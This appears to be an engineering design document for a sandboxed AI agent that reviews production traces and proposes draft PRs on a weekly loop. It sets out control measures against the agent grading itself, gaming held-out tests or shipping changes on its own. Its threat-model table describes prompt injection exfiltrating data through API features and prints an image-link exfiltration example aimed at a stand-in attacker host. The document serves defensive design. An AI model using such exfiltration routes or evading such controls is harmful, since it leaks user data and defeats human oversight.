# Ask improvement loop v4: one agent, a tool server, a draft PR for a person

Draft v1, 2026-12-21. Replaces the v2/v3 plans of closed PR #687 and the stack #688–#691, which built around a weekly
labelling queue. The code those PRs hold (the reviewer, the Langfuse client, release stamping, the weekly job) is copied
from their branches into the milestones below; the queue, the random passes and the long report are not.

## 1. Goal

**Each week, one improvement agent reads Ask's production week, finds what went wrong and why, proposes one small
change, writes the tests, runs the experiments and hands a draft PR with eval results to a person.** Nothing merges or
deploys on its own. It is a workflow, not a platform: one agent, one scheduled job, Langfuse, GitHub and the evals we
already have.

> **Example:** four answers in a week read an amount in lakh as rupees. The agent groups them, traces the cause to a
> catalog column with no unit note, adds one `defects` line, saves three cases that fail today, runs today's Ask
> against the changed Ask, and opens a draft PR `improve/amount-units` showing 3 of 3 targets fixed and no
> regressions. A person reads it and merges, or closes it with a reason.

## 2. Architecture

```
Sangam Ask ──traces (with release)──► Langfuse ◄── thumbs up/down (new, M3)
                                         │  traces · scores · dataset ask-regression · experiment runs
                                         ▼
 improve.yml (private repo sangam-improve: daily serious check, Monday full run)
 ┌──────────────────────────────────────────────────────────────────────────────┐
 │  sandbox: reaches only the Anthropic proxy and the tool server               │
 │    Improvement agent (Claude Code headless + improve-ask skill)              │
 │    review · group · diagnose · propose · generate tests · run experiments    │
 └───────────┬───────────────────────────────────────┬──────────────────────────┘
             │ tool calls                            │ patch + cause chain
             ▼                                       ▼
   tool server (holds Langfuse + DB keys)      publish step (only holder of the GitHub token)
   review_traces · rank_problems · get_trace   refuses patches touching tests, graders,
   save_cases · run_experiment                 backend/improve/; strips links and images
                                               from model text; opens a draft PR
                                                     │
                                                     ▼
                                    draft PR: problem · cause · change · eval results
                                                     ▼
                                    a person approves ──► merge ──► Deploy (by hand)
```

| Step | How | From |
|---|---|---|
| Review | `review_traces(since)`: one Sonnet call per answer, returns a short table (id, useful, first failure, category, severity, thumbs). The agent gets a summary, never 50 full chats. | `review.py` (#689) |
| Group | `rank_problems()`: code only. Severity × answers, a thumbs-down counts double, 2+ answers needed. Marks "fixed on master, needs Deploy" when a commit after the live release touches the same rule or skill, and "tried before" from `history.jsonl`. The agent picks up to three. | new; release from #690 |
| Diagnose | `get_trace(id)` for one full chat, plus a read-only sangam checkout and `history.jsonl`. A cause chain whose every link cites a trace or `file:line`. | new tool, skill rewritten |
| Propose | One edit: a rule, a skill line, a `defects` line. A change that needs app code is written up as a hand-off. | skill rule exists |
| Generate tests | `save_cases(cases)`: 1–3 cases into the Langfuse dataset `ask-regression`, kept only if they fail on today's Ask. | new |
| Run experiments | `run_experiment(patch)`: today's Ask vs the changed Ask as Langfuse experiment runs, targets first (~$2), the wider set only if they pass ($6–10). Returns verdict lines and run links. | `gate.py`, `experiment.py` |

## 3. Two hard lines

1. **The agent cannot grade itself.** `run_experiment` runs outside the sandbox; held-out cases and the judge never
   enter it. The PR's eval section is copied from the tool's output, not written by the agent.
   *Why:* an agent aiming for a pass could write "no regressions" into the PR or tune its edit on held-out questions.
2. **The agent cannot ship.** It hands over a patch. The publish step refuses a patch touching `backend/tests/`,
   graders, `backend/improve/` or `.github/`, checks the PR text for names, and opens a draft. Only that step holds the
   GitHub token, and master protection blocks a merge without review.

Also kept: privacy and security failures open an urgent issue and are never fixed by the agent; every paid tool checks
the monthly cap; `IMPROVE_ENABLED` turns the loop off; questions, answers and names stay in Langfuse and the private
repo, and sangam gets ids and counts.

## 4. Carried over from the #687 reviews

Each finding was raised against v3's sandbox and applies to v4 unchanged.

| Finding | Where it lands in v4 |
|---|---|
| Injected trace text can exfiltrate through the project's own Anthropic key (server tools, `mcp_servers`, URL-sourced image or document blocks). | The sandbox's Anthropic proxy allowlists the body: `POST /v1/messages`, client tools only, `text`/`base64` sources only. It drops any incoming `x-api-key`/`Authorization` and injects the workspace key. M4 exit checks each. |
| Model-written text in a GitHub issue or PR can leak data through GitHub's image proxy (`![](https://attacker/?d=…)`). | The job and the publish step strip or escape links and images in every model-written field. A planted case carries an image URL that must not render. |
| "Same day" escalation is false with a Monday-only job. | The job runs daily on unreviewed traces; serious ones open an urgent issue that day. Monday adds the weekly issue and the agent. |
| A sample misses a wrong fact in an ordinary-looking answer. | The reviewer reads every trace in the window that has no `review_llm` score (not `answer_audit`, which every trace has). |
| A failed escalation can be dropped once its trace leaves the window. | A serious trace is retried every run, whatever its age, until its urgent issue exists; after 3 failed tries the job fails loudly. |
| The reviewer cannot see an instruction inside an encrypted web-search page. | Said plainly: it cannot catch that injection. The weekly issue counts answers that used web tools, so a person can spot-check them. |
| Held-out cases must stay out of the fixer's reach without breaking the gate's L3. | Held-out cases live only where `run_experiment` runs; the sandbox and `save_cases` never see them. Where that is in Actions is open call 5. |
| AWS traces may carry `environment=aws`, not `production`, and be skipped. | M2's first step counts a week of Ask traces by environment, and the job reads every environment that serves real users. |
| Prompt text can grow round by round outside `instructions.md`. | The publish step reports words added per file; a PR that grows the editable set past a budget says so in its title. |

## 5. Milestones

One PR each, a stop for review after each.

### M1: every trace names the release that answered it ($0)
- **Problem:** "fixed on master, needs Deploy" needs to know which commit answered. *Example:* the jargon fix was
  already on master, and a session went into diagnosing it again.
- **Change:** `tracing.release()` reads `SANGAM_RELEASE` (the full sha, baked into the AWS image by `deploy-aws.yml`
  and `deploy.sh`), then `LANGFUSE_RELEASE`, then Vercel's sha, so one commit is one release whichever path deployed
  it. Copied from #690, plus the CI build arg #690 missed.
- **Exit:** merged and Deployed; a production Ask trace after the Deploy carries the deployed commit as its release.

### M2: the daily review and the weekly issue (~$1 a week)
- **Problem:** failures are found only when someone reads traces. *Example:* a member-only line reaching a non-member
  would sit unseen until someone opened that chat.
- **Change:** `CANNED_STOPS` in `app/ask/middleware.py`; `backend/improve/` copied from #688/#689/#691 without the queue, random passes, trust rule or long
  report. `improve.yml` in the private repo (renamed from `observe.yml`): daily, review every unscored trace, write
  `review_llm`, open an urgent issue per serious one; Mondays, a short issue (counts by category with trace links,
  context signals, spend under the cap). Links and images stripped from model text.
- **Exit:** a week of daily runs and one Monday issue produced unattended; the planted privacy case opens one urgent
  issue and its image does not render; no trace is reviewed twice.

### M3: thumbs, and the tool server's read tools ($0 extra)
- **Problem:** the loop hears only its own reviewer. *Example:* a member who sees a wrong amount and leaves leaves no
  signal.
- **Change:** a thumbs up/down under Ask answers, written as a Langfuse score (design system updated in the same PR).
  The tool server with `review_traces`, `rank_problems`, `get_trace`.
- **Exit:** `rank_problems` on a real week names three problems with trace links, and the author agrees they are the
  right three or says why not.

### M4: the agent, tests, experiments, the draft PR ($15–25 a week)
- **Problem:** a cause is found only when someone asks for a session.
- **Change:** the improve-ask skill rewritten for the six steps; the sandbox and its proxy (section 4);
  `save_cases` with the must-fail-today check; `run_experiment` in Actions; the publish step; `history.jsonl`, one
  line per attempt, written by code.
- **Exit:** two Monday runs, each chosen problem ending as a draft PR, "needs Deploy" or a recorded discard. The author
  reads each cause chain against its evidence and marks agree or disagree. No verdict is set in advance. The proxy and
  publish-step checks of section 4 each pass.

### M5: check the reviewer, monthly (~15 minutes a month)
- **Problem:** a reviewer wrong about a category sends the agent after a problem that isn't there. *Example:* it once
  failed answers for showing citation chips.
- **Change:** first Monday of the month, 20 answers (10 flagged, 10 passes) in one Langfuse queue; `notes.py` reads the
  labels. A category under 8 of 10 agreement stops reaching `rank_problems` until the reviewer prompt is fixed.
- **Exit:** one check done, agreement shown per category as counts.

Deferred until a PR shows the need: a pairwise judge, a production replay, LLM clustering.

## 6. Cost

| Part | Each week |
|---|---|
| Review, ~50 answers | ~$1 (measured $0.98 for 57) |
| The agent's reasoning | $3–9 |
| `run_experiment`, targets | ~$2 each |
| `run_experiment`, wider set | $6–10 each, only when targets pass |

About $15–25 a week from M4. The $60 monthly cap covers two to three weeks: raise it to ~$110, or limit the agent to
two problems a week.

## 7. Open calls

1. Which database `run_experiment` uses in Actions. Recommended: a read-only staging role, staff cases only, as the
   gate supports with `ENV=staging`.
2. The monthly cap: ~$110, or $60 with two problems a week.
3. A PR token for `improve/*` branches and draft PRs only, held by the publish step. Needs master protection before M4.
4. Thumbs in M3, or later.
5. Where held-out cases live for `run_experiment` in Actions, outside the sandbox.

## 8. References

- Ramp's Reflect (Langfuse): one agent scores and groups traces and proposes fixes; a person accepts or rejects.
- OpenAI's agent improvement loop (cookbook): failures become evals before the fix; a coding agent implements; a gate
  checks.
- Langfuse error analysis: start from negative user signals, note the first failure, count per category.

None of the three checks its judge's accuracy or stops the fixer gaming its grader; M5 and section 3 cover those.
